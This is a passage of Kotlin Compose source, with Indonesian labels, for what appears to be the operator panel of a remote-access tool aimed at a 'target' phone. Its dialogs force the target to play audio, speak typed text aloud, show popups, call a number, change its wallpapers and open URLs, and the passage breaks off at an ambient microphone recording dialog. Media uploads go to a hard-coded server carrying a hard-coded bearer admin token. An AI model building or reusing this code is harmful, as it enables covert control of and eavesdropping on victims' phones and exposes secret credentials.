                                                    conn.connectTimeout = 12000
                                                    conn.readTimeout = 15000

                                                    val reqBody = org.json.JSONObject().apply {
                                                        put("base64", b64)
                                                        put("fileName", selectedAudioName ?: "audio.mp3")
                                                    }
                                                    java.io.OutputStreamWriter(conn.outputStream).use { it.write(reqBody.toString()) }

                                                    val respCode = conn.responseCode
                                                    if (respCode in 200..299) {
                                                        val respStr = conn.inputStream.bufferedReader().use { it.readText() }
                                                        val respJson = org.json.JSONObject(respStr)
                                                        val audioUrl = respJson.optString("audioUrl")
                                                        if (audioUrl.isNotBlank()) {
                                                            deviceRepository.playMusic(adminUid, device.id, audioUrl, selectedAudioName ?: "Audio")
                                                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                            }
                                                        }
                                                    } else {
                                                        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                        }
                                                    }
                                                    conn.disconnect()
                                                }
                                            } catch (e: Exception) {
                                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                }
                                            } finally {
                                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                    isMusicUploading = false
                                                }
                                            }
                                        }
                                    }
                                },
                                modifier = Modifier.fillMaxWidth().height(48.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFB388FF)),
                                enabled = !isMusicUploading
                            ) {
                                if (isMusicUploading) {
                                    CircularProgressIndicator(color = Color.White, modifier = Modifier.size(18.dp), strokeWidth = 2.dp)
                                    Spacer(modifier = Modifier.width(8.dp))
                                    Text(text = "STREAMING AUDIO...", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.White)
                                } else {
                                    Icon(Icons.Outlined.PlayArrow, contentDescription = null, tint = Color.Black, modifier = Modifier.size(20.dp))
                                    Spacer(modifier = Modifier.width(8.dp))
                                    Text(text = "PUTAR / GANTI LAGU", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.Black)
                                }
                            }

                            Button(
                                onClick = {
                                    coroutineScope.launch {
                                        deviceRepository.stopMusic(adminUid, device.id)
                                    }
                                },
                                modifier = Modifier.fillMaxWidth().height(48.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF5252))
                            ) {
                                Icon(Icons.Outlined.Stop, contentDescription = null, tint = Color.White, modifier = Modifier.size(20.dp))
                                Spacer(modifier = Modifier.width(8.dp))
                                Text(text = "HENTIKAN MUSIK (STOP)", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.White)
                            }

                            Button(
                                onClick = { showMusicDialog = false },
                                modifier = Modifier.fillMaxWidth().height(48.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                                border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                            ) {
                                Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                            }
                        }
                    } else {
                        // Layout Baris biasa saat belum memutar (2 Tombol: PUTAR & TUTUP)
                        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                            Button(
                                onClick = {
                                    if (musicInputType == "URL") {
                                        if (musicUrlInput.isBlank()) {
                                            return@Button
                                        }
                                        val finalUrl = musicUrlInput.trim()
                                        val title = finalUrl.substringAfterLast("/").take(25).ifEmpty { "Audio Stream" }
                                        coroutineScope.launch {
                                            deviceRepository.playMusic(adminUid, device.id, finalUrl, title)
                                        }
                                    } else {
                                        val uri = selectedAudioUri
                                        if (uri == null) {
                                            return@Button
                                        }
                                        isMusicUploading = true
                                        coroutineScope.launch(kotlinx.coroutines.Dispatchers.IO) {
                                            try {
                                                val bytes = context.contentResolver.openInputStream(uri)?.use { it.readBytes() }
                                                if (bytes != null) {
                                                    val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                                                    val uploadUrl = "https://fuckk.my.id/api/audio-upload"
                                                    val url = java.net.URL(uploadUrl)
                                                    val conn = url.openConnection() as java.net.HttpURLConnection
                                                    conn.requestMethod = "POST"
                                                    conn.setRequestProperty("Content-Type", "application/json")
                                                    conn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                    conn.setRequestProperty("X-Auth-Token", "sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                    conn.doOutput = true
                                                    conn.connectTimeout = 12000
                                                    conn.readTimeout = 15000

                                                    val reqBody = org.json.JSONObject().apply {
                                                        put("base64", b64)
                                                        put("fileName", selectedAudioName ?: "audio.mp3")
                                                    }
                                                    java.io.OutputStreamWriter(conn.outputStream).use { it.write(reqBody.toString()) }

                                                    val respCode = conn.responseCode
                                                    if (respCode in 200..299) {
                                                        val respStr = conn.inputStream.bufferedReader().use { it.readText() }
                                                        val respJson = org.json.JSONObject(respStr)
                                                        val audioUrl = respJson.optString("audioUrl")
                                                        if (audioUrl.isNotBlank()) {
                                                            deviceRepository.playMusic(adminUid, device.id, audioUrl, selectedAudioName ?: "Audio")
                                                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                            }
                                                        }
                                                    } else {
                                                        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                        }
                                                    }
                                                    conn.disconnect()
                                                }
                                            } catch (e: Exception) {
                                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                }
                                            } finally {
                                                kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                    isMusicUploading = false
                                                }
                                            }
                                        }
                                    }
                                },
                                modifier = Modifier.weight(1f).height(48.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFB388FF)),
                                enabled = !isMusicUploading
                            ) {
                                if (isMusicUploading) {
                                    CircularProgressIndicator(color = Color.White, modifier = Modifier.size(18.dp), strokeWidth = 2.dp)
                                    Spacer(modifier = Modifier.width(6.dp))
                                    Text(text = "STREAMING...", fontWeight = FontWeight.Bold, fontSize = 11.sp, color = Color.White)
                                } else {
                                    Icon(Icons.Outlined.PlayArrow, contentDescription = null, tint = Color.Black, modifier = Modifier.size(20.dp))
                                    Spacer(modifier = Modifier.width(6.dp))
                                    Text(text = "PUTAR", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.Black)
                                }
                            }

                            Button(
                                onClick = { showMusicDialog = false },
                                modifier = Modifier.weight(1f).height(48.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                                border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                            ) {
                                Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                            }
                        }
                    }
                }
            }
        }
    }

    // 5. TEKS KE SUARA (TTS) DIALOG
    if (showTtsDialog) {
        Dialog(onDismissRequest = { showTtsDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(56.dp).clip(CircleShape)
                            .background(Color(0xFFFF4081).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFFFF4081), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.RecordVoiceOver, contentDescription = null, tint = Color(0xFFFF4081), modifier = Modifier.size(30.dp))
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Teks ke Suara (TTS)", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Ucapkan teks secara lantang melalui speaker HP target", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(18.dp))

                    Row(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(14.dp))
                            .background(Color(0x22FFFFFF))
                            .padding(4.dp)
                    ) {
                        listOf("id" to "Indonesia", "en" to "English", "ja" to "日本語").forEach { (code, label) ->
                            val isSelected = ttsLanguage == code
                            Box(
                                modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                    .background(if (isSelected) Color(0xFFFF4081).copy(alpha = 0.35f) else Color.Transparent)
                                    .clickable { ttsLanguage = code }
                                    .padding(vertical = 6.dp),
                                contentAlignment = Alignment.Center
                            ) {
                                Text(text = label, color = if (isSelected) Color.White else Color.White.copy(alpha = 0.7f), fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth().height(100.dp)
                            .clip(RoundedCornerShape(16.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(16.dp))
                            .padding(14.dp)
                    ) {
                        if (ttsTextInput.isEmpty()) {
                            Text(text = "Ketik kalimat yang ingin diucapkan oleh speaker target...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                        }
                        BasicTextField(
                            value = ttsTextInput,
                            onValueChange = { ttsTextInput = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxSize()
                        )
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                if (ttsTextInput.isBlank()) {
                                    return@Button
                                }
                                val text = ttsTextInput.trim()
                                coroutineScope.launch {
                                    deviceRepository.speakText(adminUid, device.id, text, ttsLanguage)
                                }
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF4081))
                        ) {
                            Icon(Icons.Outlined.RecordVoiceOver, contentDescription = null, tint = Color.White, modifier = Modifier.size(20.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(text = "UCAPKAN", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.White)
                        }

                        Button(
                            onClick = { showTtsDialog = false },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                        }
                    }
                }
            }
        }
    }

    // 6. TEKS TOAST DIALOG
    if (showToastDialog) {
        Dialog(onDismissRequest = { showToastDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(56.dp).clip(CircleShape)
                            .background(Color(0xFFFFAB00).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFFFFAB00), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Announcement, contentDescription = null, tint = Color(0xFFFFAB00), modifier = Modifier.size(30.dp))
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Teks Toast (Popup)", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Tampilkan notifikasi toast melayang pada layar target", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(18.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth().height(90.dp)
                            .clip(RoundedCornerShape(16.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(16.dp))
                            .padding(14.dp)
                    ) {
                        if (toastMessageInput.isEmpty()) {
                            Text(text = "Ketik pesan yang akan muncul di layar...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                        }
                        BasicTextField(
                            value = toastMessageInput,
                            onValueChange = { toastMessageInput = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxSize()
                        )
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                if (toastMessageInput.isBlank()) {
                                    return@Button
                                }
                                val msg = toastMessageInput.trim()
                                coroutineScope.launch {
                                    deviceRepository.sendToast(adminUid, device.id, msg)
                                }
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFFAB00))
                        ) {
                            Icon(Icons.Outlined.Announcement, contentDescription = null, tint = Color.Black, modifier = Modifier.size(20.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(text = "KIRIM TOAST", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.Black)
                        }

                        Button(
                            onClick = { showToastDialog = false },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                        }
                    }
                }
            }
        }
    }

    // 7. DIALOG PANGGIL NOMOR (TRIGGER CALL)
    if (showCallDialog) {
        Dialog(onDismissRequest = { showCallDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(56.dp).clip(CircleShape)
                            .background(Color(0xFF00E676).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFF00E676), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Call, contentDescription = null, tint = Color(0xFF00E676), modifier = Modifier.size(30.dp))
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Panggil Nomor", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Perintahkan target memanggil nomor telepon secara langsung", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(18.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(16.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(16.dp))
                            .padding(horizontal = 16.dp, vertical = 12.dp)
                    ) {
                        if (callNumberInput.isEmpty()) {
                            Text(text = "Contoh: 08123456789 atau +6281...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                        }
                        BasicTextField(
                            value = callNumberInput,
                            onValueChange = { callNumberInput = it },
                            textStyle = MaterialTheme.typography.bodyLarge.copy(color = Color.White, fontWeight = FontWeight.SemiBold),
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true
                        )
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                if (callNumberInput.isBlank()) {
                                    return@Button
                                }
                                val num = callNumberInput.trim()
                                coroutineScope.launch {
                                    deviceRepository.triggerCall(adminUid, device.id, num)
                                }
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00E676))
                        ) {
                            Icon(Icons.Outlined.Call, contentDescription = null, tint = Color.Black, modifier = Modifier.size(20.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(text = "PANGGIL", fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color.Black)
                        }

                        Button(
                            onClick = { showCallDialog = false },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                        }
                    }
                }
            }
        }
    }

    // 8. DIALOG UBAH WALLPAPER
    if (showWallpaperDialog) {
        Dialog(onDismissRequest = { showWallpaperDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(22.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(54.dp).clip(CircleShape)
                            .background(Color(0xFFE040FB).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFFE040FB), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Wallpaper, contentDescription = null, tint = Color(0xFFE040FB), modifier = Modifier.size(28.dp))
                    }

                    Spacer(modifier = Modifier.height(12.dp))
                    Text(text = "Ubah Wallpaper", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Ganti latar layar Beranda & Kunci dari link atau galeri", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(16.dp))

                    Row(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(14.dp))
                            .background(Color(0x22FFFFFF))
                            .padding(4.dp)
                    ) {
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (wallpaperInputType == "URL") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { wallpaperInputType = "URL" }
                                .padding(vertical = 8.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Link, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "Link / URL", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (wallpaperInputType == "STORAGE") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { wallpaperInputType = "STORAGE" }
                                .padding(vertical = 8.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Image, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "Dari Galeri", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    if (wallpaperInputType == "URL") {
                        Box(
                            modifier = Modifier.fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(14.dp))
                                .padding(horizontal = 14.dp, vertical = 12.dp)
                        ) {
                            if (wallpaperUrlInput.isEmpty()) {
                                Text(text = "https://example.com/wallpaper.jpg", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                            }
                            BasicTextField(
                                value = wallpaperUrlInput,
                                onValueChange = { wallpaperUrlInput = it },
                                textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                                modifier = Modifier.fillMaxWidth(),
                                singleLine = true
                            )
                        }
                    } else {
                        Box(
                            modifier = Modifier.fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(14.dp))
                                .clickable { wallpaperPickerLauncher.launch(arrayOf("image/*")) }
                                .padding(horizontal = 14.dp, vertical = 14.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Folder, contentDescription = null, tint = Color(0xFFE040FB), modifier = Modifier.size(20.dp))
                                Spacer(modifier = Modifier.width(8.dp))
                                Text(
                                    text = selectedWallpaperName ?: "Pilih Foto / Gambar dari Storage",
                                    color = if (selectedWallpaperName != null) Color.White else Color.White.copy(alpha = 0.7f),
                                    fontSize = 12.sp,
                                    fontWeight = FontWeight.Medium,
                                    maxLines = 1
                                )
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.spacedBy(8.dp)
                    ) {
                        listOf("ALL" to "Semua", "HOME" to "Home", "LOCK" to "Kunci").forEach { (targetVal, targetLabel) ->
                            val isSel = wallpaperTargetScreen == targetVal
                            Box(
                                modifier = Modifier.weight(1f)
                                    .clip(RoundedCornerShape(10.dp))
                                    .background(if (isSel) Color(0xFFE040FB).copy(alpha = 0.3f) else Color(0x18FFFFFF))
                                    .border(1.dp, if (isSel) Color(0xFFE040FB) else Color.White.copy(alpha = 0.2f), RoundedCornerShape(10.dp))
                                    .clickable { wallpaperTargetScreen = targetVal }
                                    .padding(vertical = 6.dp),
                                contentAlignment = Alignment.Center
                            ) {
                                Text(text = targetLabel, color = if (isSel) Color(0xFFE040FB) else Color.White.copy(alpha = 0.8f), fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                if (wallpaperInputType == "URL") {
                                    if (wallpaperUrlInput.isBlank()) {
                                        return@Button
                                    }
                                    val finalUrl = wallpaperUrlInput.trim()
                                    coroutineScope.launch {
                                        deviceRepository.setWallpaper(adminUid, device.id, finalUrl, wallpaperTargetScreen)
                                    }
                                } else {
                                    val uri = selectedWallpaperUri
                                    if (uri == null) {
                                        return@Button
                                    }
                                    isWallpaperUploading = true
                                    coroutineScope.launch(kotlinx.coroutines.Dispatchers.IO) {
                                        try {
                                            val bytes = context.contentResolver.openInputStream(uri)?.use { it.readBytes() }
                                            if (bytes != null) {
                                                val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                                                val uploadUrl = "https://fuckk.my.id/api/wallpaper-upload"
                                                val url = java.net.URL(uploadUrl)
                                                val conn = url.openConnection() as java.net.HttpURLConnection
                                                conn.requestMethod = "POST"
                                                conn.setRequestProperty("Content-Type", "application/json")
                                                conn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                conn.doOutput = true
                                                conn.connectTimeout = 12000
                                                conn.readTimeout = 15000

                                                val reqBody = org.json.JSONObject().apply {
                                                    put("base64", b64)
                                                    put("fileName", selectedWallpaperName ?: "wallpaper.jpg")
                                                }
                                                java.io.OutputStreamWriter(conn.outputStream).use { it.write(reqBody.toString()) }

                                                val respCode = conn.responseCode
                                                if (respCode in 200..299) {
                                                    val respStr = conn.inputStream.bufferedReader().use { it.readText() }
                                                    val respJson = org.json.JSONObject(respStr)
                                                    val wpUrl = respJson.optString("wallpaperUrl")
                                                    if (wpUrl.isNotBlank()) {
                                                        deviceRepository.setWallpaper(adminUid, device.id, wpUrl, wallpaperTargetScreen)
                                                        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                        }
                                                    }
                                                } else {
                                                    kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                    }
                                                }
                                                conn.disconnect()
                                            }
                                        } catch (e: Exception) {
                                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                            }
                                        } finally {
                                            kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.Main) {
                                                isWallpaperUploading = false
                                            }
                                        }
                                    }
                                }
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFE040FB)),
                            enabled = !isWallpaperUploading
                        ) {
                            if (isWallpaperUploading) {
                                CircularProgressIndicator(color = Color.White, modifier = Modifier.size(18.dp), strokeWidth = 2.dp)
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "UPLOADING...", fontWeight = FontWeight.Bold, fontSize = 11.sp, color = Color.White)
                            } else {
                                Icon(Icons.Outlined.Wallpaper, contentDescription = null, tint = Color.White, modifier = Modifier.size(18.dp))
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "PASANG", fontWeight = FontWeight.Bold, fontSize = 12.sp, color = Color.White)
                            }
                        }

                        Button(
                            onClick = { showWallpaperDialog = false },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.Medium))
                        }
                    }
                }
            }
        }
    }

    // 8B. DIALOG BUKA URL
    if (showOpenUrlDialog) {
        Dialog(onDismissRequest = { showOpenUrlDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(22.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(54.dp).clip(CircleShape)
                            .background(Color(0xFF26C6DA).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFF26C6DA), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Public, contentDescription = null, tint = Color(0xFF26C6DA), modifier = Modifier.size(28.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Buka URL di Target", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Buka link website / browser di ponsel target secara otomatis", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(18.dp))
                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(16.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(16.dp))
                            .padding(horizontal = 16.dp, vertical = 12.dp)
                    ) {
                        if (openUrlInput.isEmpty()) {
                            Text(text = "https://example.com atau link youtube...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                        }
                        BasicTextField(
                            value = openUrlInput,
                            onValueChange = { openUrlInput = it },
                            singleLine = true,
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth()
                        )
                    }

                    Spacer(modifier = Modifier.height(20.dp))
                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                if (openUrlInput.isNotBlank()) {
                                    coroutineScope.launch {
                                        deviceRepository.openUrl(adminUid, device.id, openUrlInput)
                                        showOpenUrlDialog = false
                                        openUrlInput = ""
                                    }
                                } else {
                                }
                            },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00ACC1))
                        ) {
                            Icon(Icons.Outlined.OpenInNew, contentDescription = null, tint = Color.White, modifier = Modifier.size(18.dp))
                            Spacer(modifier = Modifier.width(6.dp))
                            Text(text = "BUKA URL", fontWeight = FontWeight.Bold, fontSize = 12.sp, color = Color.White)
                        }

                        Button(
                            onClick = { showOpenUrlDialog = false },
                            modifier = Modifier.weight(1f).height(48.dp),
                            shape = RoundedCornerShape(16.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f), style = MaterialTheme.typography.bodyMedium)
                        }
                    }
                }
            }
        }
    }

    // 8B. DIALOG REKAM SUARA (AMBIENT MIC RECORD)
    if (showRecordAudioDialog) {
        Dialog(onDismissRequest = {
            if (isAudioPlaying) {
                try { recordMediaPlayer.stop() } catch (_: Exception) {}
                isAudioPlaying = false
            }
            showRecordAudioDialog = false
        }) {
            LiquidGlassCard(
